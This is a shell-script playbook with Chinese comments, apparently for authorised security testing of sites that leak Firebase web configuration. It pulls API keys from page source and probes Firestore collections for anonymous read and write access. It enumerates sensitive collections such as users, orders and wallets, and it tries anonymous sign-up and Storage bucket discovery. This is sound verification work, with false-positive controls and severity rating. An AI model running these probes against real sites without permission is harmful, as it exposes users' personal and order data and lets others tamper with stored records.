# ============================================================
# Firebase Web 配置泄露 → Firestore 集合匿名读 判定链路
# 靶标形态：SPA（本站示例 https://<TARGET_HOST>），首页或主 bundle 内联 Firebase Web SDK 配置
# 前置：零凭据（无账号 / 无 Cookie / 无 Authorization），只需能访问站点首页与 firestore.googleapis.com
# 目的：区分「安全规则真的对某集合放匿名 read」与「进程内代理/中间盒把所有请求改写成 200」
# ============================================================

T=https://<TARGET_HOST>
K='<FIREBASE_API_KEY>'      # 现取，勿抄死值
P='<PROJECT_ID>'            # 现取；注意 projectId != 站点域名
C='<COLLECTION>'            # 从前端 bundle 取，形如 collection(fb.db,"reviews")
FS="https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents"

# ---------- 0) 取配置 ----------
curl -sS "$T/" -o index.html; wc -c index.html
grep -oE 'apiKey:\s*"[^"]+"'      index.html | head
grep -oE 'projectId:\s*"[^"]+"'   index.html | head
grep -oE 'storageBucket:\s*"[^"]+"' index.html | head
grep -oE 'messagingSenderId:\s*"[^"]+"' index.html | head
# 配置不在 HTML 时，去外部 chunk 里找：
#   grep -rnE 'firebaseConfig|initializeApp|apiKey' <js_dir> | head
# 顺手看是否把写操作也挂到了全局对象（window._XX_FB = {addDoc,updateDoc,setDoc,deleteDoc}）
# —— 有的话说明前端具备写能力，但服务端规则仍可能拒绝，必须实测（见第 3 步）

# ---------- 1) 主判据：匿名读业务集合 ----------
curl -sS -w '\nHTTP=%{http_code} LEN=%{size_download}\n' \
  "$FS/$C?key=$K&pageSize=300"
#   成立：200 + {"documents":[{"name":"...","fields":{...}}]}
#   典型字段：userId / orderId / rewarded / status / rating / name / product / ts
#   若 pageSize=300 只回少量文档且无 nextPageToken ⇒ 该集合本身数据量小，影响面按 low 评
#   字段语义价值：userId↔orderId↔rewarded 的关联可把站内用户与订单号绑起来，供其它订单接口做枚举索引

# ---------- 2) 伪项目对照（关键：排除假 200） ----------
curl -sS -w '\nHTTP=%{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/${P}-nope-9988/databases/(default)/documents/$C?key=$K&pageSize=1"
#   期望 403 {"error":{"code":403,"status":"PERMISSION_DENIED",
#             "message":"Permission denied on resource project <P>-nope-9988."}}
#   若伪项目也回 200/文档 ⇒ 前面的 200 不可信（代理/中间盒伪造），本条结论作废

# ---------- 3) 阴性对照 A：匿名写 ----------
curl -sS -o - -w '\nHTTP=%{http_code}\n' -X POST \
  "$FS/$C?key=$K" -H 'Content-Type: application/json' \
  -d '{"fields":{"name":{"stringValue":"AUTHZ_PROBE"},"text":{"stringValue":"authorization probe"},"rating":{"integerValue":"1"},"status":{"stringValue":"approved"},"userId":{"stringValue":"0"},"orderId":{"stringValue":"PROBE"},"ts":{"integerValue":"1"}}}'
#   期望 403 {"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}
#   若 200 且回读到文档 ⇒ 规则连写都放开，严重度上调为可篡改；同时必须清理写入的探针文档并写进报告

# ---------- 4) 阴性对照 B：其它集合是否同样放行 ----------
for c in orders users products coupons codes giftcards wallet settings tickets; do
  printf '%-12s ' "$c"
  curl -sS -o /dev/null -w '%{http_code}\n' "$FS/$c?key=$K&pageSize=1"
  sleep 3
done
#   全 403（Missing or insufficient permissions）⇒ 规则是「逐集合白名单」，只有第 1 步命中的集合被显式放行
#   若多个集合 200 ⇒ 规则整体开放，重新评级（可能 high），不要沿用本条 low 的结论

# ---------- 5) 权限边界提升路线（通常全封，先打一遍再决定投入） ----------
# 5.1 匿名注册 → 期望 400 ADMIN_ONLY_OPERATION（该 Web API key 禁用了 Identity Toolkit 的匿名建号）
curl -sS -o - -w '\nHTTP=%{http_code}\n' -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' -d '{"returnSecureToken":true}'
# 5.2 Storage 桶是否存在（三个候选桶名：<project>.firebasestorage.app / <project>.appspot.com / <project>）
for b in "$P.firebasestorage.app" "$P.appspot.com" "$P"; do
  printf '%-40s ' "$b"
  curl -sS -o /dev/null -w '%{http_code}\n' "https://firebasestorage.googleapis.com/v0/b/$b/o"
done
#   全 404 The specified bucket does not exist ⇒ 未开通 Storage，无第二条数据面